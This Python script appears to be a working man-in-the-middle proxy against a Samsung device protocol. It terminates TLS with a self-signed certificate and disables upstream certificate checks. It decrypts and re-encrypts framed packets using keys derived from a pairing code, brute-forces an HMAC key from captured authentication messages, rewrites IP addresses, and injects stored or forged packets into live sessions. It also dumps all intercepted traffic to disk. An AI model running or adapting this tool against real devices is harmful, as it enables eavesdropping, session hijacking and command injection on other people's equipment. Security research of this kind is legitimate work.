#!/usr/bin/env python3
import argparse
import asyncio
import contextlib
import ssl
import sys

import time

from pwn import *

import subprocess
from typing import Mapping, Optional, Sequence

import json

import hashcode
import decrypt_pkts
from datetime import datetime, timezone

RANGES_FROM = [
#   ((1, 1), False),
]
RANGES_TO = [
   ((23, 25), False),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
    # ((1, 1), True),
]

# Change me
INJECT_DIR = ''

DUMP_DIR = 'dumps'

start_key = None
actual_key = None
srcip = None
ip_map = {}

sess_dir = ''
pkt_idx = 0

upstreams = []

def run_program(
    program: str,
    args: Sequence[str] = (),
    *,
    timeout: Optional[float] = None,
    cwd: Optional[str] = None,
    env: Optional[Mapping[str, str]] = None,
    combine_stderr: bool = False,
    strip_trailing_newline: bool = True,
) -> str:
    cmd = [program, *args]
    completed = subprocess.run(
        cmd,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT if combine_stderr else subprocess.PIPE,
        timeout=timeout,
        cwd=cwd,
        env=env,
        check=False,
    )
    if completed.returncode != 0:
        raise subprocess.CalledProcessError(
            completed.returncode,
            cmd,
            output=completed.stdout,
            stderr=completed.stderr,
        )
    out = completed.stdout
    if strip_trailing_newline and out.endswith("\n"):
        out = out[:-1]
    return out

def hexdump(data: bytes, width: int = 16):
    for i in range(0, len(data), width):
        chunk = data[i:i+width]
        hex_bytes = " ".join(f"{b:02x}" for b in chunk)
        ascii_part = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        yield f"{i:08x}  {hex_bytes:<{width*3}}  |{ascii_part}|"

def inspect(label: str, data: bytes):
    # Placeholder hook: hex-print each chunk
    print(f"[{label}] {len(data)} bytes")
    i = 0
    for line in hexdump(data):
        if i == 10:
            break
        i += 1
        print(line)

def write_file(data, direction, decrypted = False, suffix = ''):
    global sess_dir
    global pkt_idx

    now = datetime.now(timezone.utc)
    if suffix:
        suffix = '_' + suffix
    stamp = f"{now:%Y%m%d_%H%M%S}_{now.microsecond // 1000:03d}Z{suffix}"
    fn = f'{DUMP_DIR}/{sess_dir}/{direction}_{pkt_idx}_{stamp}'
    print(sess_dir, fn)
    if decrypted:
        fn += '_decrypted.txt'
        fl = 'w+'
    else:
        fn += '.bin'
        fl = 'wb+'
    with open(fn, fl) as fobj:
        fobj.write(data)
    pkt_idx += 1

def modify(label: str, data: bytes, upstream: str, write = True) -> bytes:
    # 127.0.0.1 -> 192.168.0.217
    # 192.168.0.145 -> 10.0.2.2
    # 10.0.2.16 -> 192.168.0.217

    global srcip
    global ip_map
    global start_key

    newkey = None

    if label.startswith('client'):
        src_ip = srcip
        direction = 'to'
    else:
        src_ip = ip_map[upstream]
        direction = 'from'
    if write:
        write_file(data, direction, decrypted = False)
    def f(x):
        print("before", x)
        if write:
            write_file(x, direction, decrypted = True)
        for (k, v) in ip_map.items():
            x = x.replace(k, v)

        if 'authMsg' in x:
            j = json.loads(x)
            str1 = j['authMsg']
            str2 = j['hmac']
            # Not us
            if len(str1) >= 5:
                yy = run_program('./brute_hmac', [str1, str2])
                print("newkey:", yy)
                newkey = binascii.unhexlify(yy.strip().encode())

        print("after", x)
        return x

    keys = [start_key, actual_key]
    done_dec = False
    err = None
    for key in keys:
        try:
            data = decrypt_pkts.repack_pkt(data, key, src_ip, f)
            done_dec = True
            break
        except Exception as e:
            err = e
    if not done_dec:
        print(err)
        data = decrypt_pkts.basic_repack_pkt(data, src_ip)
        inspect(label, data)
        pass

    if newkey:
        start_key = newkey

    write_file(data, direction, decrypted = False, suffix = 'modded')
    return data

import asyncio, contextlib

async def relay_framed(reader: asyncio.StreamReader,
                       writer: asyncio.StreamWriter,
                       label: str,
                       upstream: str,
                       max_frame: int = 64 * 1024 * 1024):
    """
    Read frames: [4-byte big-endian length][payload], inspect payload,
    then forward header+payload. Closes writer on exit.
    """
    try:
        while True:
            # Read 4-byte length header
            try:
                hdr = await reader.readexactly(4)
            except asyncio.IncompleteReadError:
                # Clean EOF before header -> other side closed
                break

            length = int.from_bytes(hdr, "big", signed=False)
            if length > max_frame:
                print(f"[{label}] frame too large: {length} > {max_frame}")
                break

            # Read payload
            try:
                payload = await reader.readexactly(length)
            except asyncio.IncompleteReadError:
                print(f"[{label}] truncated frame (wanted {length}); closing")
                break

            # Inspect *payload only*
            # inspect(label, payload)
            if payload:
                payload = modify(label, payload, upstream)

            # Forward header + payload unchanged
            # writer.write(hdr)
            if payload:
                writer.write(p32(len(payload), endian = 'big'))
            else:
                writer.write(hdr)
            if payload:
                writer.write(payload)
            await writer.drain()
    finally:
        with contextlib.suppress(Exception):
            writer.write_eof()
        writer.close()
        with contextlib.suppress(Exception):
            await writer.wait_closed()

async def handle_client(client_reader, client_writer, upstream_host, upstream_port, upstream_ssl):
    peer = client_writer.get_extra_info("peername")
    print(f"Incoming TLS client from {peer}")

    done = False
    while not done:
        try:
            up_reader, up_writer = await asyncio.open_connection(
                upstream_host, upstream_port, ssl=upstream_ssl, server_hostname=None
            )
            done = True
        except Exception as e:
            print(f"Upstream dial failed to {upstream_host}:{upstream_port}: {e}")
            time.sleep(1)
        # client_writer.close()
        # with contextlib.suppress(Exception):
        #     await client_writer.wait_closed()
        # return

    print(f"Connected: {peer} <-> {upstream_host}:{upstream_port}")

    upstreams.append(up_writer)

    # Bidirectional piping
    c2u = asyncio.create_task(relay_framed(client_reader, up_writer, "client->upstream", upstream_host))
    u2c = asyncio.create_task(relay_framed(up_reader, client_writer, "upstream->client", upstream_host))

    # When either direction completes, cancel the other.
    done, pending = await asyncio.wait({c2u, u2c}, return_when=asyncio.FIRST_COMPLETED)
    for task in pending:
        task.cancel()
        with contextlib.suppress(Exception):
            await task

    print(f"Closed: {peer} <-> {upstream_host}:{upstream_port}")

def parse_host_port(spec: str, default_host: str = "0.0.0.0"):
    if spec.startswith(":"):
        host = default_host
        port = int(spec[1:])
    elif ":" in spec:
        host, p = spec.rsplit(":", 1)
        port = int(p)
    else:
        host = default_host
        port = int(spec)
    return host, port

async def send_raw(writer: asyncio.StreamWriter, data: bytes):
    writer.write(data)
    await writer.drain()
    await asyncio.sleep(0.25)
    return

async def inject_to_all(payload: bytes):
    global upstreams

    print("[inject] begin injection")
    if len(upstreams) == 0:
        print("[inject] No active connections.")
        return
    payload = modify('client', payload, '')
    frame = len(payload).to_bytes(4, "big") + payload
    tasks = []
    for upstream_writer in upstreams:
        tasks.append(asyncio.create_task(send_raw(upstream_writer, frame)))
        print(f"[inject] queued {len(payload)} bytes upstream")
    await asyncio.gather(*tasks, return_exceptions=True)
    print(f"[inject] sent to {len(tasks)} connection(s)")


def wait_file():
    while True:
        try:
            f = open('/tmp/continuesignal')
            time.sleep(5)
            return
        except:
            time.sleep(1)

async def console_injector(payload):
    """
    Press ENTER to send payload to all active connections.
    Type hex and press ENTER to send that exact payload instead.
    Ctrl+C or EOF to exit the server.
    """
    loop = asyncio.get_running_loop()
    print(f"[inject] Ready. Press ENTER to send payload.")
    idx = 0
    while True:
        try:
            line = await loop.run_in_executor(None, wait_file)
        except (EOFError, KeyboardInterrupt):
            print("[inject] console closed")
            return
        if idx >= len(payload):
            continue
        for i, p in enumerate(payload[idx]):
            print(f"[inject] injecting payload {i} of group {idx}")
            await inject_to_all(p)
        idx += 1

def read_file(fn):
    with open(fn, 'rb') as f:
        d = f.read()
    return d

def fetch_payloads(direction):
    global RANGES_FROM
    global RANGES_TO
    global INJECT_DIR
    global start_key

    ret = []
    if INJECT_DIR != '':
        ranges = RANGES_FROM if direction == "from" else RANGES_TO
        files = os.listdir(INJECT_DIR)
        for range_ in ranges:
            (l, r), enc = range_
            file_range = []
            for i in range(l, r + 1):
                file_range.append([
                    read_file(f'{INJECT_DIR}/{fn}') for fn in files
                    if int(fn.split('_')[0]) == i
                ][0])
                if enc:
                    plain = file_range[-1]
                    file_range[-1] = plain[:32] + decrypt_pkts.encrypt_java_aes_cbc(plain[32:], start_key)
            ret.append(file_range)
    return ret

async def amain():
    ap = argparse.ArgumentParser(description="TLS splice proxy on :9999")
    ap.add_argument("--listen", help="listen address, e.g. :9999 or 0.0.0.0:9999", default = ":9400")
    ap.add_argument("--upstream", help="upstream address, e.g. 203.0.113.42:9999", required=True)
    ap.add_argument("--ip1", help="Original IP 1", required=True)
    ap.add_argument("--newip1", help="IP to replace IP 1", required=True)
    ap.add_argument("--ip2", help="Original IP 2", required=True)
    ap.add_argument("--newip2", help="IP to replace IP 2", required=True)
    ap.add_argument("--srcip", help="Source IP on network with Samsung", required=True)
    ap.add_argument("-c", "--code", required=True, help="10 character code / base64")
    ap.add_argument("--cert", default="server.crt", help="path to server certificate (PEM)")
    ap.add_argument("--key", default="server.key", help="path to server private key (PEM)")
    ap.add_argument("--inject", choices=["from", "to"], default=None,
                help="Enable console-triggered injection toward 'up' (to upstream) or 'down' (to client).")

    args = ap.parse_args()

    global start_key
    global actual_key
    global ip_map
    global srcip

    if len(args.code) != 10:
        try:
            actual_key = base64.urlsafe_b64decode(args.code)[6:38]
            start_key = actual_key[-3:]
        except:
            print('Parsing b64 failed')
            exit()
    else:
        if not hashcode.verify_hash(args.code):
            print('Code checksum failure')
            exit()

        start_key = hashcode.get_key(args.code)
    ip_map[args.ip1] = args.newip1
    ip_map[args.ip2] = args.newip2

    ip_map['127.0.0.1'] = args.newip1
    srcip = args.srcip

    listen_host, listen_port = parse_host_port(args.listen)
    upstream_host, upstream_port = parse_host_port(args.upstream, default_host=None)

    # Server-side TLS context (uses your self-signed cert)
    server_ssl = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_ssl.minimum_version = ssl.TLSVersion.TLSv1_2
    server_ssl.load_cert_chain(certfile=args.cert, keyfile=args.key)

    # Upstream TLS context: explicitly trust ANY certificate (per request)
    upstream_ssl = ssl.create_default_context()
    upstream_ssl.check_hostname = False
    upstream_ssl.verify_mode = ssl.CERT_NONE
    # upstream_ssl.minimum_version = ssl.TLSVersion.TLSv1_2  # optional

    server = await asyncio.start_server(
        lambda r, w: handle_client(r, w, upstream_host, upstream_port, upstream_ssl),
        listen_host, listen_port, ssl=server_ssl
    )

    addrs = ", ".join(str(s.getsockname()) for s in server.sockets or [])
    print(f"Listening (TLS) on {addrs}")
    print(f"Proxying to tls://{upstream_host}:{upstream_port} (certificate verification DISABLED)")

    global sess_dir

    sess_dir = f'{listen_host}_{upstream_host}_{args.code}'
    try:
        os.mkdir(DUMP_DIR)
    except:
        pass

    try:
        os.mkdir(f'{DUMP_DIR}/{sess_dir}')
    except:
        pass

    # try:
    #     async with server:
    #         await server.serve_forever()
    # except asyncio.CancelledError:
    #     pass

    inj_task = None

    if args.inject:
        payloads = fetch_payloads(args.inject)
        if len(payloads):
            inj_task = asyncio.create_task(console_injector(payloads))

    try:
        async with server:
            await server.serve_forever()
    except asyncio.CancelledError:
        pass
    finally:
        if inj_task:
            inj_task.cancel()
            with contextlib.suppress(Exception):
                await inj_task

def main():
    try:
        os.remove('/tmp/continuesignal')
    except:
        pass
    try:
        asyncio.run(amain())
    except KeyboardInterrupt:
        print("\nShutting down...")

if __name__ == "__main__":
    main()
